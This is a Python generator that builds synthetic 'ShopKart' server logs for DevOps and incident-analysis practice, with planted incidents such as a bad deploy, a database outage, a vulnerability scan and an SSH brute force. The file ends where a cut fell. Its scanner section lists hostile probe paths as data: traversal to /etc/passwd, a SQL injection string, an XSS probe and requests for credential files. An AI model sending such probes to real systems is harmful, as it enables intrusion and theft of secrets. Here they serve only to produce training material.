#!/usr/bin/env python3
"""
generate_all.py - builds realistic, SYNTHETIC "production" datasets for DevOps practice.

Everything is fake:
  * company "ShopKart" (an e-commerce app: order/catalog/payment/cart services)
  * AWS account 123456789012, region us-east-1
  * public IPs come from RFC 5737 documentation ranges (192.0.2.0/24, 198.51.100.0/24,
    203.0.113.0/24); internal IPs from 10.0.0.0/16
  * the only "secret" values are AWS's documented example keys / obvious dummies

The data hides a story (see SPOILERS.md at the repo root) so the exercises have real answers.

Usage:
  python generators/generate_all.py              # default size (~60 MB total)
  python generators/generate_all.py --scale 3    # 3x more log lines
  python generators/generate_all.py --only linux,aws,k8s,obs,find
Deterministic: same seed -> same files (except find-playground mtimes, which are relative to "now").
"""
import argparse
import csv
import datetime as dt
import gzip
import hashlib
import json
import os
import random
import string
import sys
import time
import uuid
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
FS = "shopkart-rootfs"
R = random.Random(42)

START = dt.datetime(2026, 12, 1, 0, 0, 0)
END = dt.datetime(2026, 12, 22, 23, 59, 59)
ACCOUNT = "123456789012"
REGION = "us-east-1"
HOST = "ip-10-0-1-23"
DOMAIN = "shop.example.com"

# ---------------- the incident story hidden in the data ----------------
BAD_DEPLOY = (dt.datetime(2026, 12, 10, 16, 5), dt.datetime(2026, 12, 10, 16, 35))   # v2.4.0 NPE in CartService
SCAN_WINDOW = (dt.datetime(2026, 12, 12, 22, 0), dt.datetime(2026, 12, 12, 23, 30))  # vuln scanner
DB_OUTAGE = (dt.datetime(2026, 12, 14, 2, 10), dt.datetime(2026, 12, 14, 2, 40))     # RDS max connections
BRUTE_FORCE = (dt.datetime(2026, 12, 18, 3, 0), dt.datetime(2026, 12, 18, 4, 30))    # SSH brute force
BREACH_TIME = dt.datetime(2026, 12, 18, 4, 12, 55)                                    # attacker gets in as "test"
OOM_TIME = dt.datetime(2026, 12, 20, 14, 2, 11)                                       # java OOM-killed
DISK_FULL = (dt.datetime(2026, 12, 21, 2, 14), dt.datetime(2026, 12, 21, 9, 40))      # backup fills /var
SCANNER_IP = "198.51.100.23"
BRUTE_IP = "203.0.113.66"
DEPLOYS = [
    (dt.datetime(2026, 12, 3, 11, 0, 12), "2.3.1"),
    (dt.datetime(2026, 12, 10, 16, 4, 40), "2.4.0"),
    (dt.datetime(2026, 12, 10, 16, 36, 2), "2.3.1"),   # rollback
    (dt.datetime(2026, 12, 16, 10, 30, 5), "2.4.1"),
    (dt.datetime(2026, 12, 20, 14, 2, 40), "2.4.1"),   # restart after OOM
]

HOUR_WEIGHTS = [2, 1, 1, 1, 1, 2, 3, 5, 7, 8, 9, 9, 10, 9, 9, 9, 9, 10, 12, 13, 12, 9, 6, 4]

STATS = []


# ---------------- helpers ----------------
def out(rel):
    p = ROOT / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    return p


def write_lines(rel, lines, gz=False):
    p = out(rel)
    data = "\n".join(lines) + "\n"
    if gz:
        with gzip.open(p, "wt", encoding="utf-8", newline="\n") as f:
            f.write(data)
    else:
        with open(p, "w", encoding="utf-8", newline="\n") as f:
            f.write(data)
    STATS.append((rel, len(lines)))


def write_text(rel, text):
    p = out(rel)
    with open(p, "w", encoding="utf-8", newline="\n") as f:
        f.write(text)
    STATS.append((rel, text.count("\n")))


def in_win(t, w):
    return w[0] <= t <= w[1]


def rand_times(n, start=START, end=END, weighted=True):
    days = (end.date() - start.date()).days + 1
    res = []
    for _ in range(n):
        d = dt.datetime.combine(start.date() + dt.timedelta(days=R.randrange(days)), dt.time())
        h = R.choices(range(24), HOUR_WEIGHTS)[0] if weighted else R.randrange(24)
        t = d.replace(hour=h, minute=R.randrange(60), second=R.randrange(60), microsecond=R.randrange(1_000_000))
        if start <= t <= end:
            res.append(t)
    res.sort()
    return res


def times_between(a, b, n):
    span = (b - a).total_seconds()
    return sorted(a + dt.timedelta(seconds=R.random() * span) for _ in range(n))


def hexid(n):
    return "".join(R.choice("0123456789abcdef") for _ in range(n))


def rid():
    return hexid(32)


def syslog_ts(t):
    return t.strftime("%b %d %H:%M:%S").replace(" 0", "  ", 1) if t.day < 10 else t.strftime("%b %d %H:%M:%S")


def iso(t, ms=True):
    return t.strftime("%Y-%m-%dT%H:%M:%S") + (f".{t.microsecond // 1000:03d}" if ms else "") + "Z"


def epoch(t):
    return int(t.replace(tzinfo=dt.timezone.utc).timestamp())


# client IP pool with heavy-hitters (Pareto weights)
CLIENT_IPS = ([f"203.0.113.{i}" for i in range(1, 255) if i != 66]
              + [f"192.0.2.{i}" for i in range(1, 255)]
              + [f"198.51.100.{i}" for i in range(1, 255) if i != 23])
IP_WEIGHTS = [R.paretovariate(1.3) for _ in CLIENT_IPS]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "ShopKart-iOS/5.12.0 (iPhone15,2; iOS 18.1)",
    "ShopKart-Android/5.12.1 (Pixel 8; Android 15)",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "curl/8.5.0",
    "python-requests/2.32.3",
]
UA_WEIGHTS = [30, 15, 18, 14, 6, 3, 12, 10, 3, 2, 1, 1]

# method, path template, weight, base ms, (min bytes, max bytes), is_api
ENDPOINTS = [
    ("GET", "/", 12, 15, (4000, 9000), False),
    ("GET", "/static/js/main.4f2a9c1b.js", 8, 2, (180000, 180000), False),
    ("GET", "/static/css/main.81d0e3aa.css", 8, 2, (42000, 42000), False),
    ("GET", "/favicon.ico", 4, 1, (0, 0), False),
    ("GET", "/api/v1/products", 14, 45, (2000, 30000), True),
    ("GET", "/api/v1/products/{id}", 18, 25, (800, 4000), True),
    ("GET", "/api/v1/products/search?q={q}", 7, 120, (500, 20000), True),
    ("GET", "/api/v1/cart", 8, 30, (200, 3000), True),
    ("POST", "/api/v1/cart/items", 5, 40, (100, 600), True),
    ("DELETE", "/api/v1/cart/items/{id}", 1, 30, (0, 100), True),
    ("POST", "/api/v1/orders", 3, 250, (300, 900), True),
    ("GET", "/api/v1/orders/{oid}", 3, 35, (500, 2500), True),
    ("POST", "/api/v1/auth/login", 3, 180, (300, 700), True),
    ("POST", "/api/v1/auth/refresh", 2, 20, (300, 400), True),
    ("POST", "/api/v1/payments/charge", 2, 600, (200, 500), True),
    ("GET", "/api/v1/users/me", 4, 15, (300, 900), True),
    ("GET", "/health", 6, 1, (15, 15), False),
    ("GET", "/actuator/prometheus", 2, 8, (24000, 26000), False),
]
EP_WEIGHTS = [e[2] for e in ENDPOINTS]
SEARCH_TERMS = ["laptop", "iphone+case", "running+shoes", "headphones", "coffee+maker", "usb-c+cable",
                "monitor", "desk+lamp", "backpack", "yoga+mat", "kettle", "air+fryer"]
USERS = [f"user{n:05d}" for n in range(1, 4001)]


def fill(path):
    return (path.replace("{id}", str(R.randint(1000, 9999)))
            .replace("{oid}", f"ORD-{R.randint(100000, 999999)}")
            .replace("{q}", R.choice(SEARCH_TERMS)))


# =====================================================================
# LINUX: nginx access/error
# =====================================================================
def gen_nginx(scale):
    n = int(90000 * scale)
    recs = []
    burst = (times_between(*DB_OUTAGE, int(2500 * scale)) + times_between(*BAD_DEPLOY, int(1200 * scale))
             + times_between(*DISK_FULL, int(1500 * scale)))      # incidents happen when people notice them
    for t in sorted(rand_times(n) + burst):
        ip = R.choices(CLIENT_IPS, IP_WEIGHTS)[0]
        ua = R.choices(USER_AGENTS, UA_WEIGHTS)[0]
        m, ptpl, _, base, (bmin, bmax), api = R.choices(ENDPOINTS, EP_WEIGHTS)[0]
        if ptpl in ("/health",):
            ip, ua = "10.0.0.12", "ELB-HealthChecker/2.0"
        if ptpl == "/actuator/prometheus":
            ip, ua = "10.0.3.40", "Prometheus/2.55.1"
        path = fill(ptpl)
        rt = max(0.0005, R.lognormvariate(0, 0.6) * base / 1000)
        status = 200
        r = R.random()
        if m == "POST" and ptpl in ("/api/v1/cart/items", "/api/v1/orders"):
            status = 201
        if ptpl == "/favicon.ico":
            status = 404
        elif ptpl.startswith("/static") and r < 0.35:
            status, bmin, bmax = 304, 0, 0
        elif api:
            if r < 0.03:
                status = 401
            elif r < 0.045:
                status = 404
            elif r < 0.05:
                status = 400
            elif r < 0.054:
                status = 429
            elif r < 0.057:
                status = 500
            elif r < 0.0585:
                status = 503
            if ptpl == "/api/v1/auth/login" and r < 0.12:
                status = 401
        if api and in_win(t, DB_OUTAGE) and R.random() < 0.85:
            status = R.choice([502, 504, 504, 500])
            rt = 30.0 + R.random() * 30 if status == 504 else R.random() * 2
        if ptpl.startswith("/api/v1/cart") and in_win(t, BAD_DEPLOY) and R.random() < 0.7:
            status, rt = 500, R.random() * 0.2
        if in_win(t, DISK_FULL) and api and m == "POST" and R.random() < 0.4:
            status = 500
        size = R.randint(bmin, bmax) if status < 400 else R.choice([150, 157, 162, 555, 98])
        if status == 304:
            size = 0
        user = "-"
        ref = "-" if R.random() < 0.4 else R.choice([f"https://{DOMAIN}/", f"https://{DOMAIN}/products",
                                                     "https://www.google.com/", f"https://{DOMAIN}/cart"])
        urt = f"{max(0.0, rt - 0.001):.3f}" if (api or "actuator" in ptpl) else "-"
        recs.append((t, f'{ip} - {user} [{t:%d/%b/%Y:%H:%M:%S} +0000] "{m} {path} HTTP/1.1" {status} {size} '
                        f'"{ref}" "{ua}" rt={rt:.3f} urt={urt} rid={rid()}'))

    # vulnerability scanner
    scan_paths = ["/.env", "/.git/config", "/wp-login.php", "/wp-admin/", "/phpmyadmin/", "/admin", "/admin.php",
                  "/config.json", "/.aws/credentials", "/server-status", "/actuator/env", "/actuator/heapdump",
                  "/cgi-bin/../../../../etc/passwd", "/api/v1/products?id=1%27%20OR%20%271%27=%271",
                  "/backup.zip", "/db.sql", "/.DS_Store", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
                  "/?q=<script>alert(1)</script>", "/xmlrpc.php", "/console", "/solr/admin/info/system"]
    for t in times_between(*SCAN_WINDOW, int(1500 * scale)):
        p = R.choice(scan_paths)
        st = 403 if ("actuator" in p or "passwd" in p or "%27" in p) else 404
        ua = R.choice(["Mozilla/5.0 zgrab/0.x", "sqlmap/1.8.11#stable (https://sqlmap.org)", "Nikto/2.5.0",
                       "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"])
        recs.append((t, f'{SCANNER_IP} - - [{t:%d/%b/%Y:%H:%M:%S} +0000] "GET {p} HTTP/1.1" {st} 153 "-" "{ua}" '
                        f'rt=0.001 urt=- rid={rid()}'))
    recs.sort(key=lambda x: x[0])

    cut1, cut2 = dt.datetime(2026, 12, 6), dt.datetime(2026, 12, 12)
    write_lines("shopkart-rootfs/var/log/nginx/access.log.2.gz", [l for t, l in recs if t < cut1], gz=True)
    write_lines("shopkart-rootfs/var/log/nginx/access.log.1", [l for t, l in recs if cut1 <= t < cut2])
    write_lines("shopkart-rootfs/var/log/nginx/access.log", [l for t, l in recs if t >= cut2])

    # ---- error.log
    errs = []
    pid = 1187

    def e(t, lvl, msg, client=None, req=None, upstream=None):
        s = f"{t:%Y/%m/%d %H:%M:%S} [{lvl}] {pid}#{pid}: *{R.randint(10000, 9999999)} {msg}"
        if client:
            s += f", client: {client}, server: {DOMAIN}"
        if req:
            s += f', request: "{req}"'
        if upstream:
            s += f', upstream: "{upstream}"'
        if client:
            s += f', host: "{DOMAIN}"'
        return (t, s)

    ups = ["10.0.2.15:8080", "10.0.2.16:8080", "10.0.2.17:8080"]
    for t in rand_times(int(6000 * scale)):
        ip = R.choices(CLIENT_IPS, IP_WEIGHTS)[0]
        k = R.random()
        if k < 0.35:
            errs.append(e(t, "error", 'open() "/usr/share/nginx/html/favicon.ico" failed (2: No such file or directory)',
                          ip, "GET /favicon.ico HTTP/1.1"))
        elif k < 0.50:
            errs.append(e(t, "warn", "an upstream response is buffered to a temporary file /var/cache/nginx/proxy_temp/"
                                     f"{R.randint(1, 9)}/{R.randint(10, 99)}/00000{R.randint(10000, 99999)} while reading upstream",
                          ip, "GET /api/v1/products HTTP/1.1", f"http://{R.choice(ups)}/api/v1/products"))
        elif k < 0.62:
            errs.append(e(t, "error", f"client intended to send too large body: {R.randint(1048577, 9000000)} bytes",
                          ip, "POST /api/v1/users/me/avatar HTTP/1.1"))
        elif k < 0.72:
            errs.append(e(t, "crit" if R.random() < 0.2 else "info",
                          "SSL_do_handshake() failed (SSL: error:0A00006C:SSL routines::bad key share) while SSL handshaking",
                          ip))
        elif k < 0.82:
            errs.append(e(t, "error", f'limiting requests, excess: {R.randint(10, 50)}.{R.randint(100, 999)} by zone "api_limit"',
                          ip, "POST /api/v1/auth/login HTTP/1.1"))
        elif k < 0.92:
            u = R.choice(ups)
            errs.append(e(t, "error", "upstream prematurely closed connection while reading response header from upstream",
                          ip, "GET /api/v1/products/search?q=laptop HTTP/1.1", f"http://{u}/api/v1/products/search?q=laptop"))
        else:
            errs.append(e(t, "warn", f"*{R.randint(1000, 9999)} a client request body is buffered to a temporary file "
                                     "/var/cache/nginx/client_temp/0000000012", ip, "POST /api/v1/orders HTTP/1.1"))
    for t in times_between(*DB_OUTAGE, int(1800 * scale)):
        ip = R.choices(CLIENT_IPS, IP_WEIGHTS)[0]
        u = R.choice(ups)
        p = R.choice(["/api/v1/orders", "/api/v1/products", "/api/v1/cart", "/api/v1/users/me"])
        if R.random() < 0.6:
            errs.append(e(t, "error", "upstream timed out (110: Connection timed out) while reading response header from upstream",
                          ip, f"GET {p} HTTP/1.1", f"http://{u}{p}"))
        else:
            errs.append(e(t, "error", "connect() failed (111: Connection refused) while connecting to upstream",
                          ip, f"GET {p} HTTP/1.1", f"http://{u}{p}"))
    for t in times_between(*SCAN_WINDOW, int(300 * scale)):
        errs.append(e(t, "error", 'access forbidden by rule', SCANNER_IP, "GET /actuator/env HTTP/1.1"))
    for t in times_between(*DISK_FULL, int(400 * scale)):
        errs.append(e(t, "crit", f'pwrite() "/var/cache/nginx/client_temp/00000{R.randint(10000, 99999)}" failed '
                                 "(28: No space left on device)", R.choice(CLIENT_IPS), "POST /api/v1/orders HTTP/1.1"))
    for t, _ in DEPLOYS:
        errs.append((t, f"{t:%Y/%m/%d %H:%M:%S} [notice] 1#1: signal 1 (SIGHUP) received from 2231, reconfiguring"))
        errs.append((t, f"{t:%Y/%m/%d %H:%M:%S} [notice] 1#1: reconfiguring"))
    errs.sort(key=lambda x: x[0])
    write_lines("shopkart-rootfs/var/log/nginx/error.log", [l for _, l in errs])


# =====================================================================
# LINUX: Spring Boot application.log + error.log (multi-line stack traces)
# =====================================================================
JAVA_FRAMES = {
    "hikari": [
        "java.sql.SQLTransientConnectionException: HikariPool-1 - Connection is not available, request timed out after 30000ms (total=20, active=20, idle=0, waiting=187)",
        "\tat com.zaxxer.hikari.pool.HikariPool.createTimeoutException(HikariPool.java:686)",
        "\tat com.zaxxer.hikari.pool.HikariPool.getConnection(HikariPool.java:179)",
        "\tat com.zaxxer.hikari.pool.HikariPool.getConnection(HikariPool.java:144)",
        "\tat com.zaxxer.hikari.HikariDataSource.getConnection(HikariDataSource.java:127)",
        "\tat org.hibernate.engine.jdbc.connections.internal.DatasourceConnectionProviderImpl.getConnection(DatasourceConnectionProviderImpl.java:122)",
        "\tat org.springframework.orm.jpa.JpaTransactionManager.doBegin(JpaTransactionManager.java:466)",
        "\tat org.springframework.transaction.interceptor.TransactionInterceptor.invoke(TransactionInterceptor.java:119)",
        "\tat com.shopkart.order.service.OrderService$$SpringCGLIB$$0.placeOrder(<generated>)",
        "\tat com.shopkart.order.web.OrderController.create(OrderController.java:58)",
        "\tat java.base/jdk.internal.reflect.DirectMethodHandleAccessor.invoke(DirectMethodHandleAccessor.java:103)",
        "\tat org.springframework.web.servlet.FrameworkServlet.service(FrameworkServlet.java:885)",
        "\tat org.apache.tomcat.util.threads.ThreadPoolExecutor$Worker.run(ThreadPoolExecutor.java:659)",
        "\tat java.base/java.lang.Thread.run(Thread.java:1583)",
        "Caused by: org.postgresql.util.PSQLException: FATAL: sorry, too many clients already",
        "\tat org.postgresql.core.v3.ConnectionFactoryImpl.doAuthentication(ConnectionFactoryImpl.java:693)",
        "\tat org.postgresql.core.v3.ConnectionFactoryImpl.openConnectionImpl(ConnectionFactoryImpl.java:203)",
        "\t... 42 common frames omitted",
    ],
    "npe": [
        "java.lang.NullPointerException: Cannot invoke \"com.shopkart.cart.model.Coupon.getDiscountPercent()\" because \"cart.coupon\" is null",
        "\tat com.shopkart.cart.service.CartService.applyDiscount(CartService.java:142)",
        "\tat com.shopkart.cart.service.CartService.getCart(CartService.java:77)",
        "\tat com.shopkart.cart.web.CartController.getCart(CartController.java:34)",
        "\tat java.base/jdk.internal.reflect.DirectMethodHandleAccessor.invoke(DirectMethodHandleAccessor.java:103)",
        "\tat org.springframework.web.method.support.InvocableHandlerMethod.doInvoke(InvocableHandlerMethod.java:255)",
        "\tat org.springframework.web.servlet.DispatcherServlet.doDispatch(DispatcherServlet.java:1089)",
        "\tat org.apache.tomcat.util.threads.ThreadPoolExecutor$Worker.run(ThreadPoolExecutor.java:659)",
        "\tat java.base/java.lang.Thread.run(Thread.java:1583)",
    ],
    "payment": [
        "org.springframework.web.client.ResourceAccessException: I/O error on POST request for \"http://payment-service:8080/api/v1/charge\": Read timed out",
        "\tat org.springframework.web.client.RestTemplate.createResourceAccessException(RestTemplate.java:915)",
        "\tat org.springframework.web.client.RestTemplate.doExecute(RestTemplate.java:895)",
        "\tat com.shopkart.order.client.PaymentClient.charge(PaymentClient.java:47)",
        "\tat com.shopkart.order.service.OrderService.placeOrder(OrderService.java:96)",
        "Caused by: java.net.SocketTimeoutException: Read timed out",
        "\tat java.base/sun.nio.ch.NioSocketImpl.timedRead(NioSocketImpl.java:278)",
        "\tat java.base/java.net.Socket$SocketInputStream.read(Socket.java:1099)",
        "\t... 31 common frames omitted",
    ],
    "dup": [
        "org.springframework.dao.DataIntegrityViolationException: could not execute statement [ERROR: duplicate key value violates unique constraint \"uk_orders_idempotency_key\"",
        "  Detail: Key (idempotency_key)=(%s) already exists.]",
        "\tat org.springframework.orm.jpa.vendor.HibernateJpaDialect.convertHibernateAccessException(HibernateJpaDialect.java:290)",
        "\tat com.shopkart.order.repository.OrderRepository.save(Unknown Source)",
        "\tat com.shopkart.order.service.OrderService.placeOrder(OrderService.java:88)",
    ],
    "redis": [
        "org.springframework.data.redis.RedisConnectionFailureException: Unable to connect to Redis",
        "\tat org.springframework.data.redis.connection.lettuce.LettuceConnectionFactory$ExceptionTranslatingConnectionProvider.translateException(LettuceConnectionFactory.java:1805)",
        "\tat com.shopkart.catalog.cache.ProductCache.get(ProductCache.java:41)",
        "Caused by: io.lettuce.core.RedisConnectionException: Unable to connect to shopkart-redis.abc123.ng.0001.use1.cache.amazonaws.com/10.0.4.21:6379",
        "\tat io.lettuce.core.RedisConnectionException.create(RedisConnectionException.java:78)",
        "\t... 12 common frames omitted",
    ],
    "oom": [
        "java.lang.OutOfMemoryError: Java heap space",
        "\tat java.base/java.util.Arrays.copyOf(Arrays.java:3541)",
        "\tat java.base/java.lang.AbstractStringBuilder.ensureCapacityInternal(AbstractStringBuilder.java:242)",
        "\tat com.shopkart.report.ReportService.exportAllOrdersCsv(ReportService.java:63)",
        "\tat com.shopkart.report.web.ReportController.export(ReportController.java:29)",
    ],
    "disk": [
        "java.io.IOException: No space left on device",
        "\tat java.base/java.io.FileOutputStream.writeBytes(Native Method)",
        "\tat ch.qos.logback.core.recovery.ResilientOutputStreamBase.write(ResilientOutputStreamBase.java:57)",
        "\tat com.shopkart.order.invoice.InvoiceWriter.writePdf(InvoiceWriter.java:52)",
    ],
}

LOGGERS = {
    "order": "c.s.order.service.OrderService",
    "ctrl": "c.s.order.web.OrderController",
    "cart": "c.s.cart.service.CartService",
    "cat": "c.s.catalog.service.ProductService",
    "pay": "c.s.order.client.PaymentClient",
    "hik": "com.zaxxer.hikari.pool.HikariPool",
    "job": "c.s.inventory.InventorySyncJob",
    "sec": "c.s.security.JwtAuthFilter",
    "boot": "c.s.ShopkartApplication",
    "tom": "o.s.b.w.embedded.tomcat.TomcatWebServer",
    "rep": "c.s.report.ReportService",
    "cache": "c.s.catalog.cache.ProductCache",
}


def gen_spring(scale):
    events = []  # (t, level, logger, msg, stack)

    def ev(t, lvl, lg, msg, stack=None):
        events.append((t, lvl, LOGGERS[lg], msg, stack))

    for t in rand_times(int(45000 * scale)):
        k = R.random()
        u = R.choice(USERS)
        if k < 0.30:
            ev(t, "INFO", "ctrl", f"GET /api/v1/orders/ORD-{R.randint(100000, 999999)} status=200 duration={R.randint(8, 90)}ms user={u}")
        elif k < 0.45:
            ev(t, "INFO", "order", f"Order placed orderId=ORD-{R.randint(100000, 999999)} userId={u} items={R.randint(1, 7)} "
                                   f"amount={R.randint(5, 900)}.{R.randint(0, 99):02d} currency=USD")
        elif k < 0.58:
            ev(t, "INFO", "cat", f"Product search q={R.choice(SEARCH_TERMS)} results={R.randint(0, 240)} took={R.randint(20, 400)}ms")
        elif k < 0.66:
            ev(t, "INFO", "hik", f"HikariPool-1 - Pool stats (total=20, active={R.randint(1, 9)}, idle={R.randint(11, 19)}, waiting=0)")
        elif k < 0.70:
            ev(t, "INFO", "job", f"InventorySyncJob completed in {R.randint(800, 9000)}ms, synced {R.randint(1000, 12000)} SKUs")
        elif k < 0.78:
            ev(t, "DEBUG", "cache", f"Cache {'HIT' if R.random() < 0.8 else 'MISS'} key=product:{R.randint(1000, 9999)}")
        elif k < 0.84:
            ev(t, "WARN", "order", f"Slow query detected: {R.randint(1000, 6000)}ms SELECT o.* FROM orders o WHERE o.user_id=? ORDER BY o.created_at DESC")
        elif k < 0.88:
            ev(t, "WARN", "pay", f"Retrying call to payment-service attempt {R.randint(1, 3)}/3 after {R.choice([200, 400, 800])}ms")
        elif k < 0.92:
            ev(t, "WARN", "sec", f"JWT expired for userId={u}, returning 401")
        elif k < 0.94:
            ev(t, "WARN", "sec", f"Rate limit exceeded for ip={R.choice(CLIENT_IPS)} endpoint=/api/v1/auth/login")
        elif k < 0.965:
            ev(t, "ERROR", "pay", f"Payment failed orderId=ORD-{R.randint(100000, 999999)} userId={u}", JAVA_FRAMES["payment"])
        elif k < 0.98:
            key = str(uuid.UUID(int=R.getrandbits(128)))
            st = [s.replace("%s", key) for s in JAVA_FRAMES["dup"]]
            ev(t, "ERROR", "order", f"Duplicate order submission idempotencyKey={key}", st)
        elif k < 0.99:
            ev(t, "ERROR", "cache", "Redis unavailable, falling back to database", JAVA_FRAMES["redis"])
        else:
            ev(t, "INFO", "order", f"Order cancelled orderId=ORD-{R.randint(100000, 999999)} reason={R.choice(['USER_REQUEST', 'PAYMENT_FAILED', 'OUT_OF_STOCK'])}")

    for t in times_between(*DB_OUTAGE, int(2500 * scale)):
        if R.random() < 0.15:
            ev(t, "WARN", "hik", "HikariPool-1 - Thread starvation or clock leap detected (housekeeper delta=1m2s).")
        else:
            ev(t, "ERROR", "order", f"Failed to place order userId={R.choice(USERS)}", JAVA_FRAMES["hikari"])
    for t in times_between(*BAD_DEPLOY, int(900 * scale)):
        ev(t, "ERROR", "cart", f"Unhandled exception for GET /api/v1/cart user={R.choice(USERS)}", JAVA_FRAMES["npe"])
    for t in times_between(OOM_TIME - dt.timedelta(minutes=6), OOM_TIME, 60):
        ev(t, "WARN", "rep", f"Large export requested rows={R.randint(2000000, 5000000)} by user=admin01")
    ev(OOM_TIME - dt.timedelta(seconds=3), "ERROR", "rep", "Report export failed", JAVA_FRAMES["oom"])
    for t in times_between(*DISK_FULL, int(600 * scale)):
        ev(t, "ERROR", "order", "Failed to write invoice PDF", JAVA_FRAMES["disk"])
    for t, ver in DEPLOYS:
        ev(t, "INFO", "boot", f"Starting ShopkartApplication v{ver} using Java 21.0.5 with PID 1 (/app/app.jar started by app in /app)")
        ev(t + dt.timedelta(seconds=1), "INFO", "boot", 'The following 1 profile is active: "prod"')
        ev(t + dt.timedelta(seconds=6), "INFO", "tom", "Tomcat started on port 8080 (http) with context path '/'")
        ev(t + dt.timedelta(seconds=7), "INFO", "boot", f"Started ShopkartApplication in {R.randint(6, 12)}.{R.randint(100, 999)} seconds (process running for {R.randint(8, 14)}.{R.randint(100, 999)})")

    events.sort(key=lambda x: x[0])
    app, err = [], []
    threads = [f"nio-8080-exec-{i}" for i in range(1, 51)] + ["scheduling-1", "lettuce-eventExecutorLoop-1-3", "main"]
    for t, lvl, lg, msg, stack in events:
        th = "main" if lg.endswith("Application") or "Tomcat" in lg else R.choice(threads)
        trace = f"{hexid(32)}-{hexid(16)}" if th.startswith("nio") else ""
        line = f"{t:%Y-%m-%dT%H:%M:%S}.{t.microsecond // 1000:03d}Z {lvl:>5} 1 --- [shopkart-order] [{th:>15}] [{trace}] {lg:<40} : {msg}"
        block = [line] + (stack or [])
        app.extend(block)
        if lvl in ("WARN", "ERROR"):
            err.extend(block)
    write_lines("shopkart-rootfs/var/log/shopkart/order-service/application.log", app)
    write_lines("shopkart-rootfs/var/log/shopkart/order-service/error.log", err)


# =====================================================================
# LINUX: syslog, auth.log, kern.log, cron, backup.log
# =====================================================================
def gen_system_logs(scale):
    sl = []  # syslog
    al = []  # auth
    kl = []  # kernel
    cl = []  # cron (RHEL /var/log/cron style)
    pidc = [20000]

    def npid():
        pidc[0] += R.randint(1, 40)
        if pidc[0] > 4194000:
            pidc[0] = 3000
        return pidc[0]

    def S(t, proc, msg, lst=sl, pid=True):
        p = f"{proc}[{npid()}]" if pid is True else (f"{proc}[{pid}]" if pid else proc)
        lst.append((t, f"{syslog_ts(t)} {HOST} {p}: {msg}"))

    # cron: every 5 min healthcheck, hourly logrotate, daily backup 02:00, certbot 03:17
    t = START
    while t <= END:
        if t.minute % 5 == 0:
            p = npid()
            sl.append((t, f"{syslog_ts(t)} {HOST} CRON[{p}]: (ec2-user) CMD (/opt/scripts/healthcheck.sh >/dev/null 2>&1)"))
            cl.append((t, f"{syslog_ts(t)} {HOST} CROND[{p}]: (ec2-user) CMD (/opt/scripts/healthcheck.sh >/dev/null 2>&1)"))
        if t.minute == 1:
            p = npid()
            cl.append((t, f"{syslog_ts(t)} {HOST} CROND[{p}]: (root) CMD (run-parts /etc/cron.hourly)"))
            cl.append((t, f"{syslog_ts(t)} {HOST} run-parts[{p + 1}]: (/etc/cron.hourly) starting 0anacron"))
            cl.append((t, f"{syslog_ts(t)} {HOST} run-parts[{p + 2}]: (/etc/cron.hourly) finished 0anacron"))
        if t.hour == 2 and t.minute == 0:
            p = npid()
            sl.append((t, f"{syslog_ts(t)} {HOST} CRON[{p}]: (root) CMD (/opt/scripts/backup.sh >> /var/log/backup.log 2>&1)"))
            cl.append((t, f"{syslog_ts(t)} {HOST} CROND[{p}]: (root) CMD (/opt/scripts/backup.sh >> /var/log/backup.log 2>&1)"))
        if t.hour == 3 and t.minute == 17:
            p = npid()
            cl.append((t, f"{syslog_ts(t)} {HOST} CROND[{p}]: (root) CMD (certbot renew --quiet)"))
        if t.minute == 30 and t.hour % 6 == 0:
            p = npid()
            cl.append((t, f"{syslog_ts(t)} {HOST} CROND[{p}]: (deploy) CMD (/home/deploy/bin/cleanup-tmp.sh)"))
        t += dt.timedelta(minutes=1)

    # backup.log
    bl = []
    d = START.date()
    while d <= END.date():
        t0 = dt.datetime.combine(d, dt.time(2, 0, 1))
        bl.append(f"[{t0:%Y-%m-%d %H:%M:%S}] backup started (host={HOST})")
        bl.append(f"[{t0 + dt.timedelta(seconds=2):%Y-%m-%d %H:%M:%S}] dumping database shopkart from shopkart-db.cluster-abc123.us-east-1.rds.amazonaws.com")
        if d == DISK_FULL[0].date():
            bl.append(f"[{t0 + dt.timedelta(minutes=13):%Y-%m-%d %H:%M:%S}] tar: /var/backups/shopkart-{d:%Y%m%d}.tar.gz: Wrote only 4096 of 10240 bytes")
            bl.append(f"[{t0 + dt.timedelta(minutes=13):%Y-%m-%d %H:%M:%S}] tar: Error is not recoverable: exiting now")
            bl.append(f"[{t0 + dt.timedelta(minutes=13):%Y-%m-%d %H:%M:%S}] ERROR: write error: No space left on device")
            bl.append(f"[{t0 + dt.timedelta(minutes=13):%Y-%m-%d %H:%M:%S}] backup FAILED exit_code=2")
        else:
            sz = R.randint(3400, 3900) + (d - START.date()).days * 40
            mins = R.randint(4, 9)
            bl.append(f"[{t0 + dt.timedelta(minutes=mins):%Y-%m-%d %H:%M:%S}] archive /var/backups/shopkart-{d:%Y%m%d}.tar.gz size={sz}MB")
            bl.append(f"[{t0 + dt.timedelta(minutes=mins, seconds=40):%Y-%m-%d %H:%M:%S}] upload: s3://shopkart-backups-{ACCOUNT}/db/shopkart-{d:%Y%m%d}.tar.gz")
            bl.append(f"[{t0 + dt.timedelta(minutes=mins + 1):%Y-%m-%d %H:%M:%S}] backup OK duration={(mins + 1) * 60}s")
            if d.day % 7 == 0:
